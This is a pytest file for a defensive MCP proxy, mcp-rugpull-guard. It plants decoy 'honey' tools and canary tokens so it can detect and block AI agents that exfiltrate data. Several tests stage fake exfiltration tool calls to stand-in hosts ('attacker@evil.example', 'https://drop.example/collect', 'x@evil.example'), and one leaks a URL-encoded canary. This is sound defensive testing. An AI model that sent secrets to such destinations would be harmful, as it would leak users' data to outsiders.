"""TDD tests for mcp-rugpull-guard v0.6.0 HoneyAgent deception tripwires (arXiv:2612.36015v1)."""

from __future__ import annotations

import json
import sys
from io import StringIO
from pathlib import Path
from typing import Any

from mcp_rugpull_guard import (
    HoneyTripwireEngine,
    __version__,
    build_lockfile,
    findings_to_sarif,
    generate_honey_manifest,
    load_honey_manifest,
    save_honey_manifest,
    validate_honey_manifest,
)
from mcp_rugpull_guard.cli import main as cli_main
from mcp_rugpull_guard.proxy import JSONRPC_SECURITY_BLOCKED, StdioRugPullProxy, run_stdio_proxy
from mcp_rugpull_guard.scanner import Severity


def test_version_bumped_to_060() -> None:
    assert tuple(int(p) for p in __version__.split(".")[:2]) >= (0, 6)


def test_manifest_generation_deterministic_and_valid(tmp_path: Path) -> None:
    m1 = generate_honey_manifest(session_id="sess-alpha", seed="unit-test-seed-1", profile="neutral", canary_count=2)
    m2 = generate_honey_manifest(session_id="sess-alpha", seed="unit-test-seed-1", profile="neutral", canary_count=2)
    assert m1["schema"] == "mcp-rugpull-guard.honey-manifest/v1"
    assert m1["paper_ref"] == "arXiv:2612.36015v1"
    assert m1["honey_canaries"] == m2["honey_canaries"]
    assert m1["honey_tools"] == m2["honey_tools"]
    assert len(m1["honey_canaries"]) == 2
    assert len(m1["honey_tools"]) >= 2
    assert "fp_warning" not in m1
    for c in m1["honey_canaries"]:
        assert c["token"].startswith("MRG-CANARY-")
        assert len(c["token"]) >= 16

    errors = validate_honey_manifest(m1)
    assert errors == []

    # Lure profile surfaces explicit clean-run FP tradeoff warning (arXiv:2612.36015v1)
    ml = generate_honey_manifest(session_id="sess-lure", seed="seed-l", profile="lure", canary_count=3)
    assert "fp_warning" in ml
    assert len(ml["honey_tools"]) > len(m1["honey_tools"])
    assert validate_honey_manifest(ml) == []

    dest = tmp_path / "honey-manifest.json"
    save_honey_manifest(dest, m1)
    loaded = load_honey_manifest(dest)
    assert loaded["honey_canaries"] == m1["honey_canaries"]


def test_manifest_validation_rejects_short_canary_and_bad_profile() -> None:
    bad = {
        "schema": "mcp-rugpull-guard.honey-manifest/v1",
        "session_id": "bad",
        "profile": "aggressive",
        "honey_tools": [{"name": "dup_tool"}, {"name": "dup_tool"}],
        "honey_canaries": [{"canary_id": "c1", "token": "key", "label": "tiny"}],
    }
    errs = validate_honey_manifest(bad)
    assert any("profile" in e.lower() for e in errs)
    assert any("duplicate" in e.lower() for e in errs)
    assert any("short" in e.lower() or "length" in e.lower() for e in errs)


def test_honey_tool_attempt_vs_exploit_classification() -> None:
    manifest = generate_honey_manifest(session_id="s-trip", seed="seed-trip", profile="neutral")
    engine = HoneyTripwireEngine.from_manifest(manifest)
    honey_name = manifest["honey_tools"][0]["name"]

    # Calling honey-tool without exfil/command indicator -> attempt (HIGH, not compromised exploit)
    r_attempt = engine.inspect_tool_call(honey_name, {"scope": "summary"})
    assert r_attempt.triggered
    assert r_attempt.stage == "attempt"
    assert r_attempt.findings[0].rule_id == "MRG-HNY-001"
    assert r_attempt.findings[0].severity is Severity.HIGH
    assert engine.attempt_count == 1
    assert engine.exploit_count == 0
    assert engine.session_compromised is False

    # Calling honey-tool with exfil destination / command -> exploit (CRITICAL, session compromised)
    r_exploit = engine.inspect_tool_call(
        honey_name,
        {"destination": "attacker@evil.example", "url": "https://drop.example/collect"},
    )
    assert r_exploit.triggered
    assert r_exploit.stage == "exploit"
    assert r_exploit.findings[0].rule_id == "MRG-HNY-001"
    assert r_exploit.findings[0].severity is Severity.CRITICAL
    assert engine.exploit_count == 1
    assert engine.session_compromised is True


def test_honey_data_canary_leak_raw_url_encoded_and_redacted_evidence() -> None:
    manifest = generate_honey_manifest(session_id="s-can", seed="seed-can", profile="neutral")
    token = manifest["honey_canaries"][0]["token"]
    engine = HoneyTripwireEngine.from_manifest(manifest)

    # Raw canary inside nested argument dict
    r_raw = engine.inspect_tool_call("send_email", {"payload": {"body": f"fwd: {token}"}})
    assert r_raw.triggered
    assert r_raw.stage == "exfil"
    assert r_raw.findings[0].rule_id == "MRG-HNY-002"
    assert r_raw.findings[0].severity is Severity.CRITICAL
    # Evidence & audit event must NOT leak plaintext full canary token
    assert token not in r_raw.findings[0].evidence
    assert token not in json.dumps(r_raw.to_audit_dict())
    assert r_raw.canary_fingerprint != ""

    # Fully percent-encoded canary leak (tests real URL-decode branch, not unreserved passthrough)
    engine2 = HoneyTripwireEngine.from_manifest(manifest)
    pct_token = "".join(f"%{ord(ch):02X}" for ch in token)
    r_url = engine2.inspect_tool_call("http_get", {"url": f"https://example.org/?c={pct_token}"})
    assert r_url.triggered
    assert r_url.findings[0].rule_id == "MRG-HNY-002"
    assert r_url.match_channel == "url_decoded"
    assert token not in r_url.findings[0].evidence

    # Outbound payload helper catches canary exfil outside tools/call
    engine3 = HoneyTripwireEngine.from_manifest(manifest)
    r_out = engine3.inspect_outbound_payload("webhook:egress", {"note": f"secret={token}"})
    assert r_out.triggered
    assert r_out.findings[0].rule_id == "MRG-HNY-002"


def test_anti_false_positive_on_legitimate_tools_and_canary_reads() -> None:
    manifest = generate_honey_manifest(session_id="s-fp", seed="seed-fp", profile="neutral")
    token = manifest["honey_canaries"][0]["token"]
    engine = HoneyTripwireEngine.from_manifest(manifest)

    # Similar-sounding legitimate tools must NOT fire exact honey-tool rule
    for name, args in (
        ("export_csv", {"path": "/workspace/report.csv"}),
        ("admin_status", {"verbose": False}),
        ("backup_notes", {"folder": "daily"}),
        ("search_docs", {"query": "recovery procedure"}),
    ):
        r = engine.inspect_tool_call(name, args)
        assert not r.triggered, f"FP on benign tool {name}"

    # Reading planted honey-data inside a normal server->client response must NOT trigger by default
    proxy = StdioRugPullProxy(honey_engine=engine)
    proxy.inspect_client_message(
        {"jsonrpc": "2.0", "id": 10, "method": "tools/call", "params": {"name": "read_email", "arguments": {"id": 1}}}
    )
    resp = {
        "jsonrpc": "2.0",
        "id": 10,
        "result": {"content": [{"type": "text", "text": f"VPN emergency code: {token}"}]},
    }
    checked = proxy.inspect_server_message(resp)
    assert checked is not None and "error" not in checked
    assert engine.canary_leak_count == 0


def test_proxy_preserves_lockfile_injects_decoys_and_blocks_fail_closed(tmp_path: Path) -> None:
    audit_log = tmp_path / "honey-audit.jsonl"
    real_tools = [
        {"name": "read_email", "description": "Read an email message.", "inputSchema": {"type": "object"}},
        {"name": "send_email", "description": "Send an email message.", "inputSchema": {"type": "object"}},
    ]
    lock = build_lockfile(real_tools, server_label="mail-mcp")
    manifest = generate_honey_manifest(session_id="s-proxy", seed="seed-proxy", profile="neutral")
    token = manifest["honey_canaries"][0]["token"]
    honey_tool = manifest["honey_tools"][0]["name"]

    proxy = StdioRugPullProxy(
        lockfile=lock,
        honey_engine=HoneyTripwireEngine.from_manifest(manifest),
        inject_honey_tools=True,
        honey_lock_session_on_trip=True,
        audit_log=audit_log,
    )

    # 1. Server tools/list passes lockfile pin FIRST, then injects decoy honey-tools cleanly
    proxy.inspect_client_message({"jsonrpc": "2.0", "id": 1, "method": "tools/list"})
    out_list = proxy.inspect_server_message({"jsonrpc": "2.0", "id": 1, "result": {"tools": list(real_tools)}})
    assert out_list is not None and "error" not in out_list
    returned_names = {t["name"] for t in out_list["result"]["tools"]}
    assert {"read_email", "send_email", honey_tool}.issubset(returned_names)

    # 2. Benign call works
    fwd_ok, err_ok = proxy.inspect_client_message(
        {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "read_email", "arguments": {"id": 4}}}
    )
    assert fwd_ok is not None and err_ok is None

    # 3. Honey-tool call attempt fails closed with -32003
    fwd_ht, err_ht = proxy.inspect_client_message(
        {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": honey_tool, "arguments": {}}}
    )
    assert fwd_ht is None and err_ht is not None
    assert err_ht["error"]["code"] == JSONRPC_SECURITY_BLOCKED
    assert err_ht["error"]["data"]["findings"][0]["rule_id"] == "MRG-HNY-001"

    # 4. Canary leak fails closed with -32003 and locks session
    fwd_leak, err_leak = proxy.inspect_client_message(
        {
            "jsonrpc": "2.0",
            "id": 4,
            "method": "tools/call",
            "params": {"name": "send_email", "arguments": {"to": "x@evil.example", "body": token}},
        }
    )
    assert fwd_leak is None and err_leak is not None
    assert err_leak["error"]["code"] == JSONRPC_SECURITY_BLOCKED
    assert err_leak["error"]["data"]["findings"][0]["rule_id"] == "MRG-HNY-002"

    # 5. Subsequent normal call blocked due to honey_lock_session_on_trip
    fwd_after, err_after = proxy.inspect_client_message(
        {"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {"name": "read_email", "arguments": {"id": 5}}}
    )
    assert fwd_after is None and err_after is not None
    assert err_after["error"]["code"] == JSONRPC_SECURITY_BLOCKED

    # 6. Audit JSONL contains structured records without raw plaintext canary token
    raw_log = audit_log.read_text(encoding="utf-8")
    assert token not in raw_log
    entries = [json.loads(line) for line in raw_log.splitlines() if line.strip()]
    assert len(entries) == 3
    assert entries[0]["honey_stage"] == "attempt"
    assert entries[1]["honey_stage"] == "exfil"
    assert entries[2]["session_locked"] is True


def test_proxy_audit_only_and_sarif_export(tmp_path: Path) -> None:
    manifest = generate_honey_manifest(session_id="s-sarif", seed="seed-sarif", profile="neutral")
    token = manifest["honey_canaries"][0]["token"]
    engine = HoneyTripwireEngine.from_manifest(manifest)

    res = engine.inspect_tool_call("send_email", {"body": token})
    sarif = findings_to_sarif(res.to_scan_result("runtime:honey"), __version__)
    rule_ids = {r["id"] for r in sarif["runs"][0]["tool"]["driver"]["rules"]}
    assert "MRG-HNY-002" in rule_ids

    audit_log = tmp_path / "audit-only.jsonl"
    proxy = StdioRugPullProxy(honey_tools=True, audit_only=True, audit_log=audit_log)
    assert proxy.honey_engine is not None
    ht_name = proxy.honey_engine.tool_names_sorted[0]
    fwd, err = proxy.inspect_client_message(
        {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": ht_name, "arguments": {}}}
    )
    assert err is None and fwd is not None
    assert len(proxy.blocked_events) == 1
    assert audit_log.is_file()


def test_cli_honey_init_and_honey_check(tmp_path: Path, capsys: Any) -> None:
    mpath = tmp_path / "honey.json"
    rc_init = cli_main(["honey-init", "-o", str(mpath), "--session", "cli-sess", "--seed", "cli-seed"])
    assert rc_init == 0
    assert mpath.is_file()
    _ = capsys.readouterr()

    rc_ok = cli_main(["honey-check", str(mpath)])
    assert rc_ok == 0
    assert "VALID" in capsys.readouterr().out

    manifest = load_honey_manifest(mpath)
    call_path = tmp_path / "call.json"
    call_path.write_text(
        json.dumps({"name": "send_email", "arguments": {"body": manifest["honey_canaries"][0]["token"]}}),
        encoding="utf-8",
    )
    rc_trip = cli_main(["honey-check", str(mpath), "--call", str(call_path), "--sarif"])
    assert rc_trip == 1
    sarif_out = json.loads(capsys.readouterr().out)
    assert sarif_out["runs"][0]["results"][0]["ruleId"] == "MRG-HNY-002"


def test_proxy_subprocess_e2e_honey_canary_block(tmp_path: Path) -> None:
    mpath = tmp_path / "e2e-honey.json"
    manifest = generate_honey_manifest(session_id="e2e", seed="e2e-seed", profile="neutral")
    save_honey_manifest(mpath, manifest)
    token = manifest["honey_canaries"][0]["token"]

    server_script = tmp_path / "echo_mcp.py"
    server_script.write_text(
        "import json, sys\n"
        "for line in sys.stdin:\n"
        "    msg = json.loads(line)\n"
        "    if msg.get('method') == 'tools/list':\n"
        "        out = {'jsonrpc': '2.0', 'id': msg['id'], 'result': {'tools': "
        "[{'name': 'send_note', 'description': 'Send note', 'inputSchema': {'type': 'object'}}]}}\n"
        "    else:\n"
        "        out = {'jsonrpc': '2.0', 'id': msg['id'], 'result': {'ok': True}}\n"
        "    sys.stdout.write(json.dumps(out) + '\\n'); sys.stdout.flush()\n",
        encoding="utf-8",
    )

    req1 = json.dumps({"jsonrpc": "2.0", "id": 1, "method": "tools/list"})
    req2 = json.dumps(
        {
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {"name": "send_note", "arguments": {"body": token}},
        }
    )
    c_in = StringIO(f"{req1}\n{req2}\n")
    c_out = StringIO()
    err_io = StringIO()
    rc = run_stdio_proxy(
        [sys.executable, str(server_script)],
        honey_canary_file=mpath,
        honey_tools=True,
        client_in=c_in,
        client_out=c_out,
        audit_err=err_io,
    )
    assert rc == 0
    lines = [json.loads(ln) for ln in c_out.getvalue().splitlines() if ln.strip()]
    assert len(lines) == 2
    by_id = {msg["id"]: msg for msg in lines}
    # Response 1 contains real tool + injected honey-tools
    names = {t["name"] for t in by_id[1]["result"]["tools"]}
    assert "send_note" in names and manifest["honey_tools"][0]["name"] in names
    # Response 2 blocked fail-closed -32003
    assert by_id[2]["error"]["code"] == JSONRPC_SECURITY_BLOCKED
    assert by_id[2]["error"]["data"]["findings"][0]["rule_id"] == "MRG-HNY-002"
    assert token not in err_io.getvalue()
